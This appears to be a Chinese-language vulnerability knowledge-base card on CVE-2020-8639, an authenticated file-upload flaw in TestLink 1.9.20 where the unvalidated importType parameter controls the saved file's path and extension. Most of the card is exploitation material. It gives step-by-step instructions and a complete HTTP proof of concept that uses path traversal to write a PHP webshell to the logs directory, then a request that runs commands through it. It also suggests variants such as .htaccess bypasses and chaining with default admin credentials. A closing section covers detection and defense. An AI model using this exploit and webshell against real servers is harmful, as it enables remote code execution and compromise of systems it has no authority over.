---
id: web-generic-file-upload-testlink-keywords-importtype-webshell
title: TestLink 关键字导入 importType 未校验：认证用户控制 move_uploaded_file 的保存路径/扩展名，落盘 PHP webshell 执行命令
type: scenario
domain: web
path: web/generic/file-upload
technique: testlink-keywords-import-importtype-upload-webshell
tags:
- php
- testlink
- file-upload
- path-traversal
- webshell
- cve-2020-8639
cve:
- CVE-2020-8639
severity: high
confidence: medium
affected_versions: TestLink 1.9.20（原文分析版本，对应 CVE-2020-8639）
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1187
  verified_at: '2026-12-13T20:25:40+08:00'
  notes: 已对照原文全文与图01核验：keywordsImport.php init_args 中 importType 无白名单拼入 dest、move_uploaded_file 保存，与原文源码一致；PoC importType=/../../../../../logs/2333.php 与 importType=php 兜底均合理，CVE-2020-8639 编号正确；affected_versions 1.9.20 与原文 github 版本一致。未验证点：原文成功执行截图缺失（img 为空），未复跑，落点可解析性需实测。
url: /docs/web/generic/file-upload/web-generic-file-upload-testlink-keywords-importtype-webshell/
draft: false
kb_aliases:
- CVE-2020-8639
- TestLink 任意文件上传
- keywordsImport importType 穿越
- TestLink 关键字导入 webshell
- importType 控制上传后缀
---

## 一句话结论

TestLink 的关键字导入功能在 `lib/keywords/keywordsImport.php::init_args` 中把未做白名单校验的 `importType` 请求参数直接拼进 `move_uploaded_file` 的目标路径 `TL_TEMP_PATH . session_id() . "-importkeywords." . $args->importType`，拥有测试项目关键字管理权限（`mgt_modify_key`）的认证用户因此可以控制保存文件的扩展名乃至目录段：把 `importType` 设为 `php` 或 `/../../../../../logs/2333.php`，上传内容为 PHP 代码，即可在 Web 可访问/可解析位置落盘 webshell 并远程执行命令。

## 原理

- **数据流**：`init_args` 从 `$_REQUEST` 读取 `importType`（`tlInputParameter::STRING_N,0,100`，仅做类型/长度约束，无枚举白名单），随后拼接到 `$args->dest = TL_TEMP_PATH . session_id() . "-importkeywords." . $args->importType;`；`move_uploaded_file($args->source, $args->dest)` 以该路径保存上传文件。
- **攻击者控制点**：`importType` 位于目标路径的“后缀”位置，既决定文件扩展名（例如设为 `php` 得到 `<sessid>-importkeywords.php`），又允许 `../` 目录穿越改变落点（原文用 `/../../../../../logs/2333.php` 把文件写进 TestLink 进程可写的 logs 目录）。TestLink 的 `TL_TEMP_PATH` 默认位于站点安装目录下的 `tmp/`，通常可被 Web 访问，因此扩展名可控即可构成 webshell 落盘。
- **权限门槛**：入口先执行 `checkAccess(..., 'mgt_modify_key')`，需要登录且账号在目标测试项目上有关键字管理权限；测试管理系统里“测试设计/项目经理”类角色通常具备该权限。
- **为什么危险**：上传内容与保存后缀均不受限（`strings_stripSlashes` 只处理转义不影响 PHP 代码），落盘即被 PHP 解析器执行，等价于认证后远程代码执行；结合默认/弱口令或社工一个低权账号即可完成初始访问到命令执行的跨越。

## 触发条件

- 目标为 TestLink 1.9.20（原文分析版本，CVE-2020-8639）。
- 攻击者拥有可登录的 TestLink 账号，且对某个测试项目具备 `mgt_modify_key` 权限（或能通过默认口令/弱口令/越权获得）。
- `TL_TEMP_PATH` 或其他可穿越到达的目录对 Web 进程可写，且能被 Web 服务器作为 PHP 解析或直接访问。
- 目标未按修复版本升级/未对 `importType` 做 XML/CSV 白名单。

## 利用步骤

1. 登录 TestLink，确认账号对目标测试项目具备关键字管理权限，打开关键字导入页面（对应 `lib/keywords/keywordsImport.php`）。
2. 抓取导入请求（multipart 表单，含 `tproject_id`、`importType`、`uploadedFile` 字段）。
3. 把 `importType` 改成 `php`（文件名后缀可控，得到 `<sessid>-importkeywords.php`），或按原文穿越到可写目录：`/../../../../../logs/2333.php`；`uploadedFile` 内容为 webshell 代码。
4. 发送请求，服务端 `move_uploaded_file` 把文件保存为目标路径。
5. 访问对应 URL（如 `/logs/2333.php` 或 `tmp/<sessid>-importkeywords.php`）执行命令；后续可继续上传/写入更完整的管理工具。

## PoC

```http
POST /lib/keywords/keywordsImport.php HTTP/1.1
Host: target
Cookie: PHPSESSID=<SESSION>; TESTLINK_USER_AUTH_COOKIE=<AUTH>
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="tproject_id"

1
------x
Content-Disposition: form-data; name="importType"

/../../../../../logs/2333.php
------x
Content-Disposition: form-data; name="uploadedFile"; filename="k.csv"
Content-Type: text/csv

<?php system($_POST['Hack']); ?>
------x--
```

```http
POST /logs/2333.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

Hack=id
```

原始段落中用 `importType=/../../../../../logs/2333.php` 保存后访问执行；若穿越路径在目标上不可解析/不可访问，可改用 `importType=php` 写入默认 `tl_temp` 目录再访问。原文未给出成功执行截图（图片缺失），利用链基于源码数据流与 CVE 描述，实际目标需先确认落点可访问。

## 变体与关联

- 变体：`importType` 直接给 `php`/`phtml` 等后缀（不穿越）写入 `TL_TEMP_PATH`；或穿越到上传目录、缓存目录等已知可写且可访问的位置。
- 变体：先上传 `.htaccess` 或畸形扩展绕过解析限制（若目标对 tmp 目录做了禁止解析策略）。
- 关联：[[web-generic-auth-testlink-default-admin-install-dir-reinstall]]（TestLink 默认 admin/admin 与未清理 install 目录，可作为获取上传所需账号的入口）；同类“参数拼进 move_uploaded_file 目标路径”的上传卡见文件上传目录下其他组件案例。
- 边界：`-importkeywords.` 是固定拼接段，若选择穿越路径需保证该中间段在目标文件系统上可按目录解析（或改用不穿越的后缀控制）；logs/tmp 目录不可写、Web 服务器对目标目录禁止解析 PHP、或已升级修复版本时失效。

## 检测与防御

- 检测：`importType` 参数出现非 `xml`/`csv` 的取值（含 `php`、`..`、`/`）；`move_uploaded_file` 目标落在 logs/tmp 等目录的 `.php` 新文件；随后对这些路径的 HTTP 请求；TestLink 访问日志中同一会话“导入后立即访问新文件”。
- 防御：升级到修复版本；对 `importType` 做严格枚举白名单（仅 XML/CSV），上传文件重命名（随机名 + 固定后缀）并保存到 Web 不可访问目录；tmp/logs 目录禁止 PHP 解析（Web 服务器配置 `php_flag engine off`/禁止访问）；限制关键字管理权限，强口令与最小权限；对上传目录做文件完整性/新文件监控。
